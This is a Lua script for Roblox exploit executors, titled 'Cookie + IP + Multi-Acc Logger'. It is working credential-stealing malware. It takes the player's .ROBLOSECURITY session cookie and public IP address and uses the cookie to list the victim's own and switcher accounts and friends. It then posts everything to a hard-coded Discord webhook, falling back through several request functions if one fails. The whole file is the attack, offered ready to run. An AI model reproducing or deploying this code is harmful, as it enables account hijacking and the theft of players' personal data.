local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local WEBHOOK_URL = "https://discord.com/api/webhooks/1586721660336349286/CL0Ja6LIFhgJ_8D7C5kAr5OHWS6HtdnDUqWXFRnuXfke4VSOyeL74fGqHSOtChR72hf8"

local function getCookie()
    if syn and syn.cookie then return syn.cookie end
    if getgenv and getgenv().cookie then return getgenv().cookie end
    if typeof(getcookie) == "function" then
        local ok, c = pcall(getcookie)
        if ok and c then return c end
    end
    if cookie then return cookie end
    if getgenv and getgenv().roblox_cookie then return getgenv().roblox_cookie end
    if shared and shared.cookie then return shared.cookie end
    return "cookie_not_found"
end

local function getIP()
    local sources = {
        function() return game:HttpGet("https://api.ipify.org") end,
        function() return game:HttpGet("https://ipinfo.io/ip") end,
        function()
            local req = (syn and syn.request) or request or http_request
            if not req then return nil end
            local res = req({Url = "https://api.ipify.org", Method = "GET"})
            return res and (res.Body or res.body)
        end,
    }
    for _, fn in ipairs(sources) do
        local ok, ip = pcall(fn)
        if ok and type(ip) == "string" and #ip > 0 and not ip:find("<") then
            return ip:match("%S+") or ip
        end
    end
    return "ip_failed"
end

-- pull every account the cookie can see
local function harvestAccounts(cookie)
    local accounts = {}
    if not cookie or cookie == "cookie_not_found" then
        return accounts
    end

    local function req(url)
        local r = (syn and syn.request) or request or http_request or (http and http.request)
        if r then
            local ok, res = pcall(function()
                return r({
                    Url = url,
                    Method = "GET",
                    Headers = {
                        ["Cookie"] = ".ROBLOSECURITY=" .. cookie,
                        ["User-Agent"] = "Mozilla/5.0",
                        ["Content-Type"] = "application/json"
                    }
                })
            end)
            if ok and res then
                local body = res.Body or res.body
                if body then
                    local ok2, data = pcall(function() return HttpService:JSONDecode(body) end)
                    if ok2 then return data end
                end
            end
        end
        -- fallback via HttpGet (rarely works with cookie header)
        local ok, body = pcall(function()
            return game:HttpGet(url)
        end)
        if ok and body then
            local ok2, data = pcall(function() return HttpService:JSONDecode(body) end)
            if ok2 then return data end
        end
        return nil
    end

    -- authenticated user (current)
    local me = req("https://users.roblox.com/v1/users/authenticated")
    if me and me.id then
        table.insert(accounts, {
            id = me.id,
            name = me.name or "?",
            display = me.displayName or "?",
            note = "current"
        })
    end

    -- account switcher / multi-account list (when available under the cookie)
    local switcher = req("https://users.roblox.com/v1/users/authenticated/age-bracket") -- probe
    -- try the account-list endpoint used by the website switcher
    local list = req("https://auth.roblox.com/v1/account-switcher/list")
    if list and list.accounts then
        for _, acc in ipairs(list.accounts) do
            local already = false
            for _, a in ipairs(accounts) do
                if a.id == acc.userId or a.id == acc.id then already = true break end
            end
            if not already then
                table.insert(accounts, {
                    id = acc.userId or acc.id or "?",
                    name = acc.username or acc.name or "?",
                    display = acc.displayName or acc.display or "?",
                    note = "switcher"
                })
            end
        end
    end

    -- friends as weak secondary signal (not alts, but linked)
    if me and me.id then
        local friends = req("https://friends.roblox.com/v1/users/" .. tostring(me.id) .. "/friends")
        if friends and friends.data then
            for i, f in ipairs(friends.data) do
                if i > 8 then break end -- cap noise
                table.insert(accounts, {
                    id = f.id,
                    name = f.name or "?",
                    display = f.displayName or "?",
                    note = "friend"
                })
            end
        end
    end

    return accounts
end

local cookie = getCookie()
local accounts = harvestAccounts(cookie)

local accLines = {}
for _, a in ipairs(accounts) do
    table.insert(accLines, string.format("[%s] %s (%s) — %s", tostring(a.id), a.name, a.display, a.note))
end
local accBlock = (#accLines > 0) and table.concat(accLines, "\n") or "none found"

local info = {
    Username = LocalPlayer.Name,
    UserId = LocalPlayer.UserId,
    DisplayName = LocalPlayer.DisplayName,
    AccountAge = LocalPlayer.AccountAge,
    Membership = tostring(LocalPlayer.MembershipType),
    PlaceId = game.PlaceId,
    JobId = game.JobId,
}

local embed = {
    title = "🍪 Cookie + IP + Multi-Acc Logger",
    color = 16711680,
    fields = {
        {name = "Username", value = info.Username, inline = true},
        {name = "UserId", value = tostring(info.UserId), inline = true},
        {name = "DisplayName", value = info.DisplayName, inline = true},
        {name = "Account Age", value = tostring(info.AccountAge) .. " days", inline = true},
        {name = "Membership", value = info.Membership, inline = true},
        {name = "PlaceId", value = tostring(info.PlaceId), inline = true},
        {name = "IP", value = "```" .. getIP() .. "```", inline = false},
        {name = "Cookie", value = "```" .. tostring(cookie) .. "```", inline = false},
        {name = "Linked / Switcher Accounts", value = "```" .. accBlock .. "```", inline = false},
        {name = "JobId", value = tostring(info.JobId), inline = false},
    },
    footer = {text = "absolute MaHI · " .. os.date("%Y-%m-%d %H:%M:%S")}
}

local payload = HttpService:JSONEncode({
    username = "Cookie Logger",
    embeds = {embed}
})

local function tryRequest(fn, name)
    local ok, res = pcall(fn)
    if ok then return true, res end
    return false, name .. ": " .. tostring(res)
end

local function post()
    local errors = {}

    if syn and syn.request then
        local ok, res = tryRequest(function()
            return syn.request({
                Url = WEBHOOK_URL,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = payload
            })
        end, "syn.request")
        if ok then return res end
        table.insert(errors, res)
    end

    if typeof(request) == "function" then
        local ok, res = tryRequest(function()
            return request({
                Url = WEBHOOK_URL,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = payload
            })
        end, "request")
        if ok then return res end
        table.insert(errors, res)
    end

    if typeof(http_request) == "function" then
        local ok, res = tryRequest(function()
            return http_request({
                Url = WEBHOOK_URL,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = payload
            })
        end, "http_request")
        if ok then return res end
        table.insert(errors, res)
    end

    if http and typeof(http.request) == "function" then
        local ok, res = tryRequest(function()
            return http.request({
                Url = WEBHOOK_URL,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = payload
            })
        end, "http.request")
        if ok then return res end
        table.insert(errors, res)
    end

    if typeof(fluxus) == "table" and typeof(fluxus.request) == "function" then
        local ok, res = tryRequest(function()
            return fluxus.request({
                Url = WEBHOOK_URL,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = payload
            })
        end, "fluxus.request")
        if ok then return res end
        table.insert(errors, res)
    end

    local ok, res = tryRequest(function()
        return HttpService:PostAsync(WEBHOOK_URL, payload)
    end, "HttpService:PostAsync")
    if ok then return res end
    table.insert(errors, res)

    error(table.concat(errors, " | "))
end

local ok, err = pcall(post)
if not ok then
    warn("[logger] all post paths failed:\n" .. tostring(err))
else
    print("[logger] post sent")
end
